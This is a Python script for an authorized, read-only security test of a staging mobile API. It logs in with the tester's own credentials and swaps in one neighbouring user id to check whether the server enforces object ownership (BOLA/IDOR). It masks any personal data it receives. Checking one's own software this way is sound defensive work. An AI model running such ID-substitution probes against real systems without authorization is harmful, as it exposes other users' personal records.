"""
Controlled BOLA verification against Charge_IN STAGING (api-chargein.m-devsecops.com).
Authorized: own app, own account, read-only (GET/list), self + ONE adjacent id, no writes, no harvesting.
Proves/!disproves whether the server validates object ownership against the JWT.
PII in any 'other' record is masked - we only demonstrate the record belongs to a different person.
"""
import json, os, sys, urllib.request, urllib.error
from pathlib import Path
BASE = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(BASE))
from config import config  # loads .env

HOST = "https://api-chargein.m-devsecops.com"
MOBILE = os.getenv("CIA_USER_MOBILE")
PIN = os.getenv("CIA_USER_PIN")
ORG = 1
COUNTRY = 120

def post(path, body, token=None, method="POST"):
    data = json.dumps(body).encode() if body is not None else None
    req = urllib.request.Request(HOST + path, data=data, method=method)
    req.add_header("Content-Type", "application/json; charset=UTF-8")
    req.add_header("Accept", "application/json")
    if token:
        req.add_header("Authorization", f"Bearer {token}")
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            return r.status, json.loads(r.read().decode() or "null")
    except urllib.error.HTTPError as e:
        return e.code, (e.read().decode()[:200] or None)
    except Exception as e:
        return None, f"ERR {e}"

def mask(v):
    s = str(v or "")
    return s if len(s) <= 4 else s[:2] + "*" * (len(s) - 4) + s[-2:]

if not MOBILE or not PIN:
    sys.exit("Missing CIA_USER_MOBILE / CIA_USER_PIN in .env")

print(f"Target: {HOST} (staging)  account mobile …{mask(MOBILE)}")

# 1) who am I
st, mode = post("/api/UserInformation/User/AuthenticationModeGetByNumber",
                {"FilterKey": MOBILE, "OrganizationId": ORG, "CountryId": COUNTRY})
print(f"[auth-mode] {st}  {mode}")
my_id = mode.get("EmployeeId") if isinstance(mode, dict) else None
role = mode.get("MasterRoleID") if isinstance(mode, dict) else None
if not my_id:
    sys.exit("Could not resolve own EmployeeId; stopping.")

# 2) fresh token
st, login = post("/api/Authentication/AppLoginV2",
                 {"ActionId": 2, "LoginID": MOBILE, "PIN": PIN, "OrganizationId": ORG, "OTP": ""})
if not isinstance(login, dict) or not login.get("Token"):
    sys.exit(f"Login failed ({st}): {str(login)[:200]}")
token = login["Token"]
my_name = login.get("EmployeeDisplayName")
print(f"[login] {st}  me = id {my_id} ({my_name}), role {role}  token acquired (len {len(token)})")

neighbor = my_id - 1  # exactly one adjacent account
print(f"\nBaseline = my id {my_id}   Probe = neighbor id {neighbor}  (one adjacent, read-only)\n")

def classify(path, body_self, body_other, owner_key):
    print(f"### {path}")
    s1, r1 = post(path, body_self, token)
    s2, r2 = post(path, body_other, token)
    print(f"   self  ({s1}): {summar(r1, owner_key)}")
    print(f"   other ({s2}): {summar(r2, owner_key)}")
    verdict = judge(s2, r1, r2, owner_key)
    print(f"   --> {verdict}\n")
    return {"path": path, "self_status": s1, "other_status": s2, "verdict": verdict}

def summar(r, owner_key):
    if isinstance(r, dict):
        oid = r.get(owner_key) or r.get("EmployeeId") or r.get("EmployeeID")
        nm = r.get("EmployeeDisplayName") or r.get("Name")
        mob = r.get("MobileNumber") or r.get("Mobile")
        return f"owner={oid} name={mask(nm)} mobile={mask(mob)}"
    if isinstance(r, list):
        return f"list[{len(r)}]"
    return str(r)[:80]

def judge(s2, r1, r2, owner_key):
    if s2 in (401, 403):
        return "SAFE (server rejected cross-user access)"
    if isinstance(r2, dict):
        oid = r2.get(owner_key) or r2.get("EmployeeId") or r2.get("EmployeeID")
        if oid and str(oid) not in (str(r1.get(owner_key) if isinstance(r1, dict) else ""), ""):
            return f"*** BOLA CONFIRMED: returned another user's record (owner {oid}) ***"
    if isinstance(r2, list) and isinstance(r1, list) and r2 and json.dumps(r2) != json.dumps(r1):
        return "*** BOLA LIKELY: neighbor id returned a different non-empty dataset ***"
    if isinstance(r2, list) and not r2:
        return "safe-ish (empty list for neighbor)"
    return "inconclusive (same/empty result — server may ignore client id)"

results = []
results.append(classify("/api/UserInformation/User/GetUserInfoById",
    {"ActionID": "2", "OrganizationID": str(ORG), "FilterKey": str(my_id)},
    {"ActionID": "2", "OrganizationID": str(ORG), "FilterKey": str(neighbor)},
    "EmployeeId"))
results.append(classify("/api/Notification/Notification/GetNotificationListByUserId",
    {"UserId": str(my_id), "PageNumber": 1, "PageSize": 5},
    {"UserId": str(neighbor), "PageNumber": 1, "PageSize": 5},
    "UserId"))

Path(BASE / "scratch" / "bola_result.json").write_text(json.dumps(results, indent=2), encoding="utf-8")
print("Saved scratch/bola_result.json")
